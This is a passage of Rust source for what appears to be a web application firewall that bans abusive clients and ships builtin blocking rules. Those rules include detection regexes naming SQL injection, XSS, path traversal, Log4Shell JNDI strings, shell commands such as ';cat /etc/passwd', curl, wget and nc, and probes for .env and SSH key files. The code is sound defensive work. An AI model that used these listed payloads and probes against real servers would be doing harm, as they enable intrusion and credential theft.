        ActionKind::Log => "log",
        ActionKind::Dom => "rewrite",
    };
    inner.recent.push_back(Hit {
        ts_ms: now_ms(),
        rule_id: rule.id.clone(),
        rule_name: rule.name.clone(),
        host_id: req.host_id.to_string(),
        ip: req.client_ip.to_string(),
        method: req.method.to_string(),
        path: req.path.to_string(),
        status,
        action,
        simulated,
    });
}

fn evidence_for(inner: &Inner, ip: &str) -> Vec<Evidence> {
    inner
        .recent
        .iter()
        .rev()
        .filter(|hit| hit.ip == ip)
        .take(EVIDENCE)
        .map(|hit| Evidence {
            ts_ms: hit.ts_ms,
            host_id: hit.host_id.clone(),
            ip: hit.ip.clone(),
            method: hit.method.clone(),
            path: hit.path.clone(),
            status: hit.status,
        })
        .collect()
}

/// Applies the host's three-step ladder: a challenge or an address ban depending on how many
/// times this offender has already been punished on this host.
///
/// The recurrence count follows the visitor cookie when the request presents a valid one;
/// otherwise it follows the address, so a client that drops cookies still climbs the ladder and
/// eventually reaches the address step. A challenge placed for a visitor is theirs alone: the
/// neighbours behind the same address keep browsing.
fn place_ban(
    store: &RuleStore,
    inner: &mut Inner,
    rule: &Rule,
    req: &RequestInfo<'_>,
) -> Option<Ban> {
    let policy = inner
        .ban_policies
        .get(req.host_id)
        .cloned()
        .unwrap_or_default();
    let raw_ip = req.client_ip.to_string();
    let ip = ban_key_for(req.client_ip);
    let visitor = req.profile.trim();
    let key = counter_key(req);
    // Already blocked: the current ban rules until it expires, without adding a strike.
    let now = now_ms();
    if ban_for(inner, &raw_ip).is_some_and(|existing| existing.until_ms > now) {
        return None;
    }

    let (count, today) = {
        let strike = inner.strikes.entry(key.to_string()).or_default();
        strike.count = strike.count.saturating_add(1);
        let day = day_index();
        if strike.day != day {
            strike.day = day;
            strike.today = 0;
        }
        strike.today = strike.today.saturating_add(1);
        (strike.count, strike.today)
    };
    // Daily cap: one ban every X cannot turn into an endless escalation.
    if rule.action.max_per_day > 0 && today > rule.action.max_per_day {
        return None;
    }
    let ttl = rule
        .action
        .escalate
        .get(count.saturating_sub(1) as usize)
        .copied()
        .unwrap_or(rule.action.ttl_s)
        .max(60);

    let mut step = policy.step(count);
    if step == BanStep::Challenge && !policy.can_challenge {
        // A host that answers with `return` or speaks gRPC has no challenge location to hand the
        // request to; the address is banned rather than letting the step do nothing.
        step = BanStep::Ip;
    }

    // The counter is cleared: the offender is now being punished, there is nothing to accumulate.
    inner.counters.retain(|(_, key_ip), _| key_ip != &key);

    match step {
        BanStep::Challenge => {
            if visitor.is_empty() {
                inner
                    .challenges
                    .mark(req.client_ip, ttl, &rule.id, &rule.name);
            } else {
                inner
                    .challenges
                    .mark_visitor(visitor, req.client_ip, ttl, &rule.id, &rule.name);
            }
            None
        }
        BanStep::Ip => {
            let ban = Ban {
                ip: ip.clone(),
                host_id: req.host_id.to_string(),
                rule_id: rule.id.clone(),
                rule_name: rule.name.clone(),
                reason: format!("{} ({} hits)", rule.name, count),
                manual: false,
                created_at_ms: now,
                until_ms: now + ttl * 1000,
                strikes: count,
                evidence: evidence_for(inner, &raw_ip),
            };
            index_ban_key(inner, &ban.ip);
            inner.bans.insert(ban.ip.clone(), ban.clone());
            store.remember_ban(inner, &ban);
            // An automatic ban used to live only in memory and a restart forgot it, while
            // `bans.json` is the truth about what is blocked. It is written here, as a manual
            // ban already is.
            store.persist_bans_locked(inner);
            Some(ban)
        }
    }
}

/// Same /64 mask for IPv6 and exact address for IPv4: an IPv6 visitor can rotate inside its
/// prefix, so bans and rate counters name the prefix, not one of its addresses.
pub fn ban_key_for(raw: &str) -> String {
    let text = raw.trim();
    let Ok(addr) = text.parse::<IpAddr>() else {
        return text.to_string();
    };
    match addr.to_canonical() {
        IpAddr::V4(v4) => v4.to_string(),
        IpAddr::V6(v6) => {
            let s = v6.segments();
            format!("{}/64", Ipv6Addr::new(s[0], s[1], s[2], s[3], 0, 0, 0, 0))
        }
    }
}

/// Key for the per-IP windows and nginx limit zones: IPv4 exact, IPv6 /64.
pub fn normalize_limit_key(raw: &str) -> String {
    ban_key_for(raw)
}

/// Canonical ban target: a single address (IPv6 becomes its /64) or a validated CIDR prefix.
/// `/0` is refused because it would ban the whole internet.
pub fn canonical_ban_target(raw: &str) -> Result<String, String> {
    let text = raw.trim();
    if text.is_empty() {
        return Err("invalid IP".to_string());
    }
    if let Some((addr_text, bits_text)) = text.split_once('/') {
        let addr: IpAddr = addr_text
            .trim()
            .parse()
            .map_err(|_| "invalid IP".to_string())?;
        let max = if addr.is_ipv4() { 32 } else { 128 };
        let bits: u8 = bits_text
            .trim()
            .parse()
            .map_err(|_| "invalid prefix length".to_string())?;
        if bits == 0 || bits > max {
            return Err(format!("prefix length must be between 1 and {max}"));
        }
        return Ok(match addr.to_canonical() {
            IpAddr::V4(v4) => {
                let net = ipv4_masked(u32::from(v4), bits);
                format!("{}/{}", Ipv4Addr::from(net), bits)
            }
            IpAddr::V6(v6) => {
                let net = ipv6_masked(u128::from(v6), bits);
                format!("{}/{}", Ipv6Addr::from(net), bits)
            }
        });
    }
    text.parse::<IpAddr>()
        .map_err(|_| "invalid IP".to_string())?;
    Ok(ban_key_for(text))
}

/// Entry from a community list: validated, never absurdly wide and never covering local,
/// loopback, link-local, multicast or carrier-grade NAT ranges.
pub fn normalize_community_target(raw: &str) -> Result<String, String> {
    let target = canonical_ban_target(raw)?;
    let (addr_text, bits) = match target.split_once('/') {
        Some((addr, bits)) => (
            addr,
            bits.parse::<u8>()
                .map_err(|_| "invalid prefix".to_string())?,
        ),
        None => (target.as_str(), if target.contains(':') { 128 } else { 32 }),
    };
    let addr: IpAddr = addr_text.parse().map_err(|_| "invalid IP".to_string())?;
    let too_wide = if addr.is_ipv4() { bits < 8 } else { bits < 16 };
    if too_wide {
        return Err("prefix too broad to import".to_string());
    }
    if is_local_network(addr) || prefix_overlaps_reserved(addr, bits) {
        return Err("private or reserved range".to_string());
    }
    Ok(target)
}

fn ipv4_masked(raw: u32, bits: u8) -> u32 {
    if bits == 0 {
        0
    } else if bits >= 32 {
        raw
    } else {
        raw & (u32::MAX << (32 - bits))
    }
}

fn ipv6_masked(raw: u128, bits: u8) -> u128 {
    if bits == 0 {
        0
    } else if bits >= 128 {
        raw
    } else {
        raw & (u128::MAX << (128 - bits))
    }
}

fn prefix_overlaps_reserved(addr: IpAddr, bits: u8) -> bool {
    match addr {
        IpAddr::V4(v4) => {
            const V4_RESERVED: [(u32, u8); 10] = [
                (0x0000_0000, 8),  // this network
                (0x0a00_0000, 8),  // private
                (0x6440_0000, 10), // carrier-grade NAT
                (0x7f00_0000, 8),  // loopback
                (0xa9fe_0000, 16), // link-local
                (0xac10_0000, 12), // private
                (0xc0a8_0000, 16), // private
                (0xc000_0000, 24), // protocol assignments
                (0xe000_0000, 4),  // multicast
                (0xf000_0000, 4),  // reserved
            ];
            let raw = u32::from(v4);
            V4_RESERVED.iter().any(|&(base, reserved_bits)| {
                let max = bits.max(reserved_bits);
                ipv4_masked(raw, max) == ipv4_masked(base, max)
            })
        }
        IpAddr::V6(v6) => {
            const V6_RESERVED: [(u128, u8); 6] = [
                (0, 128),
                (1, 128),
                (0xfc00_0000_0000_0000_0000_0000_0000_0000, 7),
                (0xfe80_0000_0000_0000_0000_0000_0000_0000, 10),
                (0xff00_0000_0000_0000_0000_0000_0000_0000, 8),
                (0x0000_0000_0000_0000_0000_ffff_0000_0000, 96),
            ];
            let raw = u128::from(v6);
            V6_RESERVED.iter().any(|&(base, reserved_bits)| {
                let max = bits.max(reserved_bits);
                ipv6_masked(raw, max) == ipv6_masked(base, max)
            })
        }
    }
}

/// Parses a CIDR ban key into its family and masked network.
fn parse_prefix_key(key: &str) -> Option<(bool, u8, u32, u128)> {
    let (addr_text, bits_text) = key.trim().split_once('/')?;
    let addr: IpAddr = addr_text.parse().ok()?;
    let bits: u8 = bits_text.parse().ok()?;
    match addr.to_canonical() {
        IpAddr::V4(v4) => {
            if bits == 0 || bits > 32 {
                return None;
            }
            Some((false, bits, ipv4_masked(u32::from(v4), bits), 0))
        }
        IpAddr::V6(v6) => {
            if bits == 0 || bits > 128 {
                return None;
            }
            Some((true, bits, 0, ipv6_masked(u128::from(v6), bits)))
        }
    }
}

fn index_ban_key(inner: &mut Inner, key: &str) {
    if let Some((v6, bits, v4, v6net)) = parse_prefix_key(key) {
        if v6 {
            inner.cidr6.insert((bits, v6net), key.to_string());
            if !inner.cidr6_bits.contains(&bits) {
                inner.cidr6_bits.push(bits);
            }
        } else {
            inner.cidr4.insert((bits, v4), key.to_string());
            if !inner.cidr4_bits.contains(&bits) {
                inner.cidr4_bits.push(bits);
            }
        }
    }
}

fn rebuild_ban_index(inner: &mut Inner) {
    inner.cidr4.clear();
    inner.cidr6.clear();
    inner.cidr4_bits.clear();
    inner.cidr6_bits.clear();
    let keys: Vec<String> = inner.bans.keys().cloned().collect();
    for key in keys {
        index_ban_key(inner, &key);
    }
}

fn ban_for<'a>(inner: &'a Inner, raw: &str) -> Option<&'a Ban> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return None;
    }
    if let Some(ban) = inner.bans.get(trimmed) {
        return Some(ban);
    }
    let normalized = ban_key_for(trimmed);
    if let Some(ban) = inner.bans.get(&normalized) {
        return Some(ban);
    }
    let Ok(addr) = trimmed.parse::<IpAddr>() else {
        return None;
    };
    match addr.to_canonical() {
        IpAddr::V4(v4) => {
            let raw = u32::from(v4);
            for bits in &inner.cidr4_bits {
                if let Some(key) = inner.cidr4.get(&(*bits, ipv4_masked(raw, *bits)))
                    && let Some(ban) = inner.bans.get(key)
                {
                    return Some(ban);
                }
            }
        }
        IpAddr::V6(v6) => {
            let raw = u128::from(v6);
            for bits in &inner.cidr6_bits {
                if let Some(key) = inner.cidr6.get(&(*bits, ipv6_masked(raw, *bits)))
                    && let Some(ban) = inner.bans.get(key)
                {
                    return Some(ban);
                }
            }
        }
    }
    None
}

/// Private ranges and loopback: the allowlist always wins (AGENTS.md).
/// Loopback, private and link-local ranges: the home network. Never a public address.
pub fn is_local_network(addr: IpAddr) -> bool {
    match addr {
        IpAddr::V4(v4) => {
            v4.is_loopback() || v4.is_private() || v4.is_link_local() || v4.is_unspecified()
        }
        IpAddr::V6(v6) => {
            v6.is_loopback()
                || v6.is_unspecified()
                || (v6.segments()[0] & 0xfe00) == 0xfc00 // fc00::/7
                || (v6.segments()[0] & 0xffc0) == 0xfe80 // fe80::/10
        }
    }
}

pub fn is_allowlisted(ip: &str) -> bool {
    let Ok(addr) = ip.trim().parse::<IpAddr>() else {
        // Without a reliable IP (request with no X-Forwarded-For) nothing is banned blindly.
        return true;
    };
    if crate::net::is_never_block(addr) {
        return true;
    }
    // A gateway that hides visitors (Docker's bridge, the LAN router) is a stranger even when
    // its address is private: treating it as home would switch the filters off for everyone.
    is_local_network(addr) && !crate::net::is_hidden_gateway(addr)
}

fn dom_cap(action: &Action) -> usize {
    let bytes = if action.max_bytes == 0 {
        DOM_DEFAULT_BYTES
    } else {
        action.max_bytes
    };
    bytes.clamp(1024, DOM_MAX_BYTES) as usize
}

fn normalize_status(status: u16, fallback: u16) -> u16 {
    if (100..=599).contains(&status) {
        status
    } else {
        fallback
    }
}

/// Maximum number of marks inside a sliding window, at any point of the series.
fn max_in_window(times: &[u64], window_ms: u64) -> usize {
    if window_ms == 0 || times.is_empty() {
        return times.len();
    }
    let mut best = 1usize;
    let mut start = 0usize;
    for end in 0..times.len() {
        while times[end].saturating_sub(times[start]) > window_ms {
            start += 1;
        }
        best = best.max(end - start + 1);
    }
    best
}

// ---------------------------------------------------------------------------------------------
// Validation and utilities
// ---------------------------------------------------------------------------------------------

pub fn validate(rule: &Rule) -> Result<(), String> {
    if rule.name.trim().is_empty() {
        return Err("the rule needs a name".to_string());
    }
    if rule.name.chars().count() > 80 {
        return Err("the name cannot exceed 80 characters".to_string());
    }
    if rule.host_id.contains('/') || rule.host_id.contains('\\') {
        return Err("invalid host_id".to_string());
    }
    if rule.when.is_empty() {
        return Err("the rule has no conditions".to_string());
    }
    if !rule.when.asn.trim().is_empty() && parse_asn_list(&rule.when.asn).is_none() {
        return Err(
            "asn must be an AS number or a list separated by | (for example 15169|13335)"
                .to_string(),
        );
    }
    if !rule.when.asn_class.trim().is_empty()
        && !matches!(
            rule.when.asn_class.trim().to_ascii_lowercase().as_str(),
            "hosting" | "other"
        )
    {
        return Err("asn_class must be hosting or other".to_string());
    }
    if rule.threshold > 0 && rule.window_s < MIN_WINDOW_S {
        return Err(format!(
            "a rule with a threshold needs a window of at least {MIN_WINDOW_S} s"
        ));
    }
    if rule.window_s > MAX_WINDOW_S {
        return Err(format!(
            "the window cannot exceed {} days",
            MAX_WINDOW_S / 86_400
        ));
    }
    if !rule.when.status.is_empty()
        && rule
            .when
            .status
            .iter()
            .any(|status| !(100..=599).contains(status))
    {
        return Err("status out of range".to_string());
    }
    if rule.is_response_rule() && !rule.action.kind.can_run_on_response() {
        return Err(
            "a response rule can only ban or log: the response has already been sent".to_string(),
        );
    }
    match rule.action.kind {
        ActionKind::Status => {
            if !(100..=599).contains(&rule.action.status) {
                return Err("the response needs a status between 100 and 599".to_string());
            }
        }
        ActionKind::Redirect => {
            if !(300..=399).contains(&rule.action.status) {
                return Err("a redirect needs a 3xx status".to_string());
            }
            let to = rule.action.to.trim();
            if to.is_empty() {
                return Err("the redirect needs a target".to_string());
            }
            if !(to.starts_with("http://") || to.starts_with("https://") || to.starts_with('/')) {
                return Err("the target must be http(s):// or an absolute path".to_string());
            }
        }
        ActionKind::Ban => {
            if rule.action.ttl_s < 60 {
                return Err("a ban shorter than 60 s is pointless".to_string());
            }
            for step in &rule.action.escalate {
                if *step < 60 {
                    return Err("each ban step must last at least 60 s".to_string());
                }
            }
        }
        ActionKind::Dom => {
            if rule.when.path.trim().is_empty() && rule.when.query.trim().is_empty() {
                return Err(
                    "a DOM rule needs a path or a query that decides when to rewrite".to_string(),
                );
            }
            if rule.threshold > 0 || rule.window_s > 0 {
                return Err(
                    "a DOM rule applies to every response: it carries no threshold or window"
                        .to_string(),
                );
            }
            let find = rule.action.find.trim();
            if find.is_empty() {
                return Err("the DOM rule needs a pattern to look for in the body".to_string());
            }
            regex::bytes::Regex::new(find).map_err(|err| format!("invalid DOM pattern: {err}"))?;
            if rule.action.replace.len() > 8192 {
                return Err("the replacement text cannot exceed 8 KiB".to_string());
            }
            if rule.action.max_bytes > DOM_MAX_BYTES {
                return Err(format!(
                    "the rewrite cap cannot exceed {} MiB",
                    DOM_MAX_BYTES / (1024 * 1024)
                ));
            }
        }
        ActionKind::Block | ActionKind::Log => {}
    }
    // Compiling once here turns a broken pattern into a form error, not into a rule
    // that never matches.
    Compiled::try_new(rule.clone())?;
    Ok(())
}

fn unique_id(inner: &Inner, wanted: &str, name: &str) -> Result<String, String> {
    let base = if wanted.trim().is_empty() {
        slug(name)
    } else {
        slug(wanted)
    };
    if base.is_empty() {
        return Err("could not derive an id from the name".to_string());
    }
    let mut candidate = base.clone();
    let mut suffix = 2;
    while inner
        .rules
        .iter()
        .any(|compiled| compiled.rule.id == candidate)
    {
        candidate = format!("{base}-{suffix}");
        suffix += 1;
        if suffix > 999 {
            return Err("too many rules with the same name".to_string());
        }
    }
    Ok(candidate)
}

fn slug(value: &str) -> String {
    let mut out = String::with_capacity(value.len());
    let mut dash = false;
    for ch in value.trim().to_lowercase().chars() {
        let mapped = match ch {
            'á' | 'à' | 'ä' | 'â' => 'a',
            'é' | 'è' | 'ë' | 'ê' => 'e',
            'í' | 'ì' | 'ï' | 'î' => 'i',
            'ó' | 'ò' | 'ö' | 'ô' => 'o',
            'ú' | 'ù' | 'ü' | 'û' => 'u',
            'ñ' => 'n',
            _ => ch,
        };
        if mapped.is_ascii_alphanumeric() {
            out.push(mapped);
            dash = false;
        } else if !dash && !out.is_empty() {
            out.push('-');
            dash = true;
        }
    }
    while out.ends_with('-') {
        out.pop();
    }
    out.truncate(48);
    out
}

fn write_atomic(path: &Path, bytes: &[u8]) -> std::io::Result<()> {
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir)?;
    }
    let tmp = path.with_extension("tmp");
    std::fs::write(&tmp, bytes)?;
    std::fs::rename(tmp, path)
}

fn read_rules_file(path: &Path) -> (Vec<Rule>, HashMap<String, Vec<Binding>>) {
    let Ok(raw) = std::fs::read_to_string(path) else {
        return (Vec::new(), HashMap::new());
    };
    let Ok(value) = serde_json::from_str::<Value>(&raw) else {
        return (Vec::new(), HashMap::new());
    };
    let list = value
        .get("rules")
        .and_then(|rules| rules.as_array())
        .cloned()
        .unwrap_or_default();
    let rules = list
        .into_iter()
        .filter_map(|item| serde_json::from_value::<Rule>(item).ok())
        .filter(|rule| validate(rule).is_ok())
        .collect();
    let bindings = value
        .get("bindings")
        .and_then(|bindings| bindings.as_object())
        .map(|map| {
            map.iter()
                .filter_map(|(host_id, list)| {
                    let list = serde_json::from_value::<Vec<Binding>>(list.clone()).ok()?;
                    Some((host_id.clone(), list))
                })
                .collect()
        })
        .unwrap_or_default();
    (rules, bindings)
}

/// Enables the builtins introduced in this version on the hosts that carry every builtin the file
/// already had. Returns whether anything changed.
fn adopt_new_builtins(inner: &mut Inner, known: &[String], added: &[String]) -> bool {
    if known.is_empty() || added.is_empty() {
        return false;
    }
    let mut changed = false;
    for bindings in inner.bindings.values_mut() {
        let carries_the_set = known
            .iter()
            .all(|id| bindings.iter().any(|binding| &binding.rule_id == id));
        if !carries_the_set {
            continue;
        }
        for id in added {
            if bindings.iter().any(|binding| &binding.rule_id == id) {
                continue;
            }
            bindings.push(Binding {
                rule_id: id.clone(),
                enabled: true,
                dry_run: None,
                action: None,
            });
            changed = true;
        }
    }
    changed
}

fn compile_all(rules: &[Rule]) -> Vec<Compiled> {
    rules
        .iter()
        .filter_map(|rule| Compiled::try_new(rule.clone()).ok())
        .collect()
}

// ---------------------------------------------------------------------------------------------
// Builtin rules
// ---------------------------------------------------------------------------------------------

/// Version of the builtin rule text. Bumping it when names or descriptions are touched makes
/// existing installations adopt the new text at startup.
const BUILTIN_REV: u32 = 7;

fn rule(
    id: &str,
    name: &str,
    description: &str,
    when: Conditions,
    threshold: u32,
    window_s: u64,
    action: Action,
) -> Rule {
    Rule {
        id: id.to_string(),
        name: name.to_string(),
        description: description.to_string(),
        enabled: true,
        dry_run: false,
        builtin: true,
        builtin_rev: BUILTIN_REV,
        host_id: String::new(),
        when,
        threshold,
        window_s,
        action,
        created_at_ms: 0,
    }
}

/// The rules that ship with the product. They answer "what can I do with this?":
/// common exploits, login brute force, the 404 storm of a directory scanner and a simulated
/// example of known scanners.
///
/// The conditions of `exploits-shell`, `probe-404`, `auth-failures`, `write-flood`,
/// `limit-429`, `refused-444`, `scraper-agents` and `bad-request-storm` are written for this
/// engine, which sees the request and the status instead of a log line.
pub fn builtin_rules() -> Vec<Rule> {
    let mut list = vec![
        rule(
            "exploits-paths",
            "Exploits · files and sensitive paths",
            "Closes what no site should ever serve: .git, .env, .ssh, .htaccess, backups and \
             database admin panels, at the root of the site or under any prefix (/blog/.env, \
             /app/phpmyadmin). Also the endpoints only a scanner asks for: the Vite dev server's \
             /@fs/ (local file read), the router exploits boaform and hnap1, PHPUnit's eval-stdin \
             and pearcmd (both remote code execution), and Actuator's env and heapdump. Visible \
             and editable, like every builtin.",
            Conditions {
                path: r"(?i)(^|/)\.(git|svn|hg|env|ds_store|htaccess|htpasswd|npmrc|aws|ssh)(/|$)|(^|/)(wp-config\.php|configuration\.php|settings\.py|backup\.(sql|zip|tar\.gz)|dump\.sql|database\.sql)$|(^|/)(phpmyadmin|pma|myadmin|adminer|dbadmin)(/|$)|(^|/)@fs/|(^|/)(boaform|hnap1)(/|$)|(^|/)vendor/phpunit/.*eval-stdin\.php|actuator/(env|heapdump)|(^|/)pearcmd\.php".to_string(),
                ..Conditions::default()
            },
            0,
            0,
            Action {
                kind: ActionKind::Status,
                status: 404,
                ..Action::default()
            },
        ),
        rule(
            "exploits-sqli",
            "Exploits · SQL injection in the query",
            "Classic SQL injection in the query string: union select, concat(, information_schema, \
             and the time-based pair sleep() and benchmark(). A blind injection needs them to ask a \
             question, and no ordinary query string carries them.",
            Conditions {
                query: r"(?i)(union.*select.*\(|union.*all.*select.*|concat.*\(|information_schema|(sleep|benchmark)\s*\()".to_string(),
                ..Conditions::default()
            },
            0,
            0,
            Action {
                kind: ActionKind::Block,
                ..Action::default()
            },
        ),
        rule(
            "exploits-injection",
            "Exploits · code injection and LFI",
            "XSS in the query — a script tag, javascript:, or one of the event handlers a tag \
             would need (onerror=, onclick=, onload=…) — plus PHP GLOBALS/_REQUEST, proc/self/environ, \
             mosConfig_, base64_decode( and a bare <?php. Answers with 403.",
            Conditions {
                query: r"(?i)(<|%3c).*script.*(>|%3e)|javascript:|on(click|load|error|mouseover|mouseout|focus|blur|submit|change)\s*=|GLOBALS(=|\[|%3d)|_REQUEST(=|\[|%3d)|proc/self/environ|mosConfig_|base64_(en|de)code\(|<\?php|%3c%3fphp".to_string(),
                ..Conditions::default()
            },
            0,
            0,
            Action {
                kind: ActionKind::Block,
                ..Action::default()
            },
        ),
        rule(
            "exploits-traversal",
            "Exploits · path traversal",
            "`../` in the path, in any of its spellings (`../`, `%2e%2e/`, `..%2f`), which is how \
             a badly written static handler walks out of its directory. A payload encoded twice \
             (`%252e%252e`) arrives here as `%2e%2e` because the engine decodes the path once \
             before matching.",
            Conditions {
                path: r"(?i)(^|/)(\.\./|%2e%2e/|\.\.%2f)".to_string(),
                ..Conditions::default()
            },
            0,
            0,
            Action {
                kind: ActionKind::Block,
                ..Action::default()
            },
        ),
        rule(
            "exploits-ssrf",
            "Exploits · SSRF and file include in parameters",
            "A parameter whose value is a URL or a system path — `?file=`, `?url=`, `?next=` —, \
             which is how a badly written include or fetch is turned into a request from the server \
             itself. It is the query half of the traversal rule: both used to be one rule with both \
             conditions, and with the engine's AND that meant neither fired unless the same request \
             carried both, so they are two rules now.",
            Conditions {
                query: r"(?i)[a-z0-9_]+=(https?://|https?%3a%2f%2f|(\.\.//?)+|/([a-z0-9_.]//?)+)".to_string(),
                ..Conditions::default()
            },
            0,
            0,
            Action {
                kind: ActionKind::Block,
                ..Action::default()
            },
        ),
        rule(
            "login-bruteforce",
            "Login brute force",
            "Three authentication failures (401/403/429) from the same IP within half an hour → 1 h ban, escalating to 6 h, 24 h and 7 days on repeat. \
             The logins are matched wherever they sit in the path (/login, /app/login, /mi-app/api/login), \
             and a wrong password on an Access list counts too wherever nginx prompts for it (its own 401 never reaches the app), because the rule reads nginx's log.",
            Conditions {
                path: r"(?i)(^|/)(login|signin|sign-in|admin|administrator|wp-login\.php|wp-admin|user/login|api/auth/login|api/login)(/|$)".to_string(),
                status: vec![401, 403, 429],
                access_auth: true,
                ..Conditions::default()
            },
            3,
            1800,
            Action {
                kind: ActionKind::Ban,
                ttl_s: 3600,
                escalate: vec![3600, 21_600, 86_400, 604_800],
                max_per_day: 3,
                ..Action::default()
            },
        ),
        rule(
            "scanner-404-storm",
            "Directory scanning (404 storm)",
            "The same IP collecting 20 `not found` responses within 10 minutes → 1 h ban, \
             escalating to 6 h, 24 h and 7 days. A directory scanner (gobuster, feroxbuster, \
             dirsearch, the fuzzing templates of nuclei) asks for paths that do not exist and \
             leaves a trail of 404s behind it; a real visitor rarely reaches twenty in ten \
             minutes. If your site carries plenty of broken links, raise the threshold before \
             trusting it, or run it in simulation first.",
            Conditions {
                status: vec![404],
                ..Conditions::default()
            },
            20,
            600,
            Action {
                kind: ActionKind::Ban,
                ttl_s: 3600,
                escalate: vec![3600, 21_600, 86_400, 604_800],
                max_per_day: 2,
                ..Action::default()
            },
        ),
        rule(
            "scanner-agents",
            "Known scanners (simulation)",
            "User-Agent of nikto, nuclei, sqlmap, gobuster, nmap and friends → 24 h ban. It ships in simulation on purpose: first it counts and shows what it would have blocked; once that looks right, simulation is turned off.",
            Conditions {
                agent: r"(?i)(nikto|nuclei|sqlmap|masscan|zgrab|gobuster|feroxbuster|dirbuster|dirb|nmap|acunetix|nessus|openvas|wpscan|hydra|whatweb|w3af|havij|appscan|webscarab|webinspect)".to_string(),
                ..Conditions::default()
            },
            0,
            0,
            Action {
                kind: ActionKind::Ban,
                ttl_s: 86_400,
                escalate: vec![86_400, 604_800],
                max_per_day: 2,
                ..Action::default()
            },
        ),
        rule(
            "exploits-shell",
            "Exploits · command execution and file wrappers",
            "Payloads that only appear when somebody is trying to run a command or read a local \
             file: php://input, expect://, data:text/html, ;cat /etc/passwd, |sh, $(…) and \
             backticks, /proc/self/environ, the JNDI string of Log4Shell, and the php-cgi \
             directives (allow_url_include, auto_prepend_file, auto_append_file) together with the \
             `%ad` argument of CVE-2024-4577. It looks at the query string, where they arrive; a \
             403 answers without reaching the app.",
            Conditions {
                query: r"(?i)(php://(input|filter|stdin)|expect://|data:text/html|;\s*(cat|id|whoami|uname|curl|wget|nc|bash|sh)\b|\|\s*(ba|z)?sh\b|\$\(|`[^`]+`|/etc/(passwd|shadow)|/proc/self/environ|\$\{jndi:|allow_url_(include|fopen)=|auto_(prepend|append)_file=|%ad[a-z])".to_string(),
                ..Conditions::default()
            },
            0,
            0,
            Action {
                kind: ActionKind::Block,
                ..Action::default()
            },
        ),
        rule(
            "probe-404",
            "Probing for secrets and backups",
            "Three `not found` answers within ten minutes whose path is a name only a probe asks \
             for — .env, .git, .aws, dump.sql, wp-config.php, phpinfo, actuator, swagger, \
             id_rsa, server-status… — → 1 h ban, escalating. The exploits rule already answers a \
             single one of these with 404; this one acts on whoever insists.",
            Conditions {
                path: r"(?i)(^|[/_.-])(env|git|svn|aws|azure|gcp|terraform|tfstate|backup|bak|dump|sql|sqlite|mdb|conf|config|settings|secrets?|credentials|passwd|shadow|id_(rsa|dsa|ecdsa|ed25519)|wp-config|phpinfo|phpmyadmin|adminer|actuator|swagger|heapdump|threaddump|ds_store|htaccess|htpasswd|npmrc|netrc|server-status)([/_.?-]|$)".to_string(),
                status: vec![404],
                ..Conditions::default()
            },
            3,
            600,
            Action {
                kind: ActionKind::Ban,
                ttl_s: 3600,
                escalate: vec![3600, 21_600, 86_400, 604_800],
                max_per_day: 3,
                ..Action::default()
            },
        ),
        rule(
            "auth-failures",
            "Authentication failures outside the login",
            "Twenty 401/403 within half an hour from the same IP → 1 h ban, escalating. The login \
             brute-force rule handles the login paths; this one covers the protected areas that \
             are not a login form (basic auth on a folder, an API key check, a private \
             download). The threshold is high on purpose: a person can mistype a password a few \
             times.",
            Conditions {
                status: vec![401, 403],
                ..Conditions::default()
            },
            20,
            1800,
            Action {
                kind: ActionKind::Ban,
                ttl_s: 3600,
                escalate: vec![3600, 21_600, 86_400, 604_800],
                max_per_day: 2,
                ..Action::default()
            },
        ),
        rule(
            "write-flood",
            "Write flood (simulation)",
            "Fifty POSTs within ten minutes from the same IP, counted when the app accepted or \
             rejected the body (200, 201, 204, 302, 400, 422, 500) → 1 h ban. Authentication and \
             `not found` answers are left to the rules for those statuses, so a write is not \
             counted twice. It ships in simulation because an editor working a CMS posts a lot \
             and this engine cannot exclude /admin or /wp-json from a regex: watch it first.",
            Conditions {
                method: "POST".to_string(),
                status: vec![200, 201, 202, 204, 207, 302, 303, 400, 422, 500],
                ..Conditions::default()
            },
            50,
            600,
            Action {
                kind: ActionKind::Ban,
                ttl_s: 3600,
                escalate: vec![3600, 21_600, 86_400],
                max_per_day: 2,
                ..Action::default()
            },
        ),
        rule(
            "limit-429",
            "Rate limit insisted on",
            "Five 429 within ten minutes from the same IP → 1 h ban, escalating. The per-host \
             limits (`limits`) answer 429 to whoever goes over them; this rule bans the client \
             that keeps coming back instead of slowing down.",
            Conditions {
                status: vec![429],
                ..Conditions::default()
            },
            5,
            600,
            Action {
                kind: ActionKind::Ban,
                ttl_s: 3600,
                escalate: vec![3600, 21_600, 86_400],
                max_per_day: 2,
                ..Action::default()
            },
        ),
        rule(
            "refused-444",
            "Refused by the vhost (444)",
            "Three requests answered with 444 within ten minutes → 1 h ban. nginx only sends 444 \
             where the configuration decided to drop the connection without answering, so the \
             judgement is the site's; the rule only acts on the client that insists on paths it \
             has already been refused.",
            Conditions {
                status: vec![444],
                ..Conditions::default()
            },
            3,
            600,
            Action {
                kind: ActionKind::Ban,
                ttl_s: 3600,
                escalate: vec![3600, 86_400],
                max_per_day: 2,
                ..Action::default()
            },
        ),
        rule(
            "bad-request-storm",
            "Malformed or refused requests (400, 405)",
            "Fifteen 400 or 405 within ten minutes from the same IP → 1 h ban. A browser does not \
             send malformed requests, and it does not insist on a method the vhost refuses either; \
             a fuzzer, a hand-written script and a scanner do, and nginx (or the app) answers 400 \
             or 405.",
            Conditions {
                status: vec![400, 405],
                ..Conditions::default()
            },
            15,
            600,
            Action {
                kind: ActionKind::Ban,
                ttl_s: 3600,
                escalate: vec![3600, 21_600, 86_400],
                max_per_day: 2,
                ..Action::default()
            },
        ),
        rule(
            "scraper-agents",
            "Libraries and empty user agents (simulation)",
            "Three requests within ten minutes whose User-Agent is a library default (curl, \
             wget, python-requests, Go-http-client, okhttp, axios, PostmanRuntime, PowerShell, \
             HeadlessChrome…) or missing altogether → 24 h ban. It ships in simulation because \
             your own monitors, cron jobs and deploy hooks use exactly those names: give each \
             one its own User-Agent and then turn the simulation off.",
            Conditions {
                agent: r"(?i)(^$|^-$|(curl|wget|python-requests|python|go-http-client|okhttp|axios|postmanruntime|node-fetch|java|ruby|php|powershell|deno|bun|scrapy|headlesschrome|libwww-perl|guzzlehttp|httpclient)([/\s;]|$))".to_string(),
                ..Conditions::default()
            },
            3,
            600,
            Action {
                kind: ActionKind::Ban,
                ttl_s: 86_400,
                escalate: vec![86_400, 604_800],
                max_per_day: 2,
                ..Action::default()
            },
        ),
        rule(
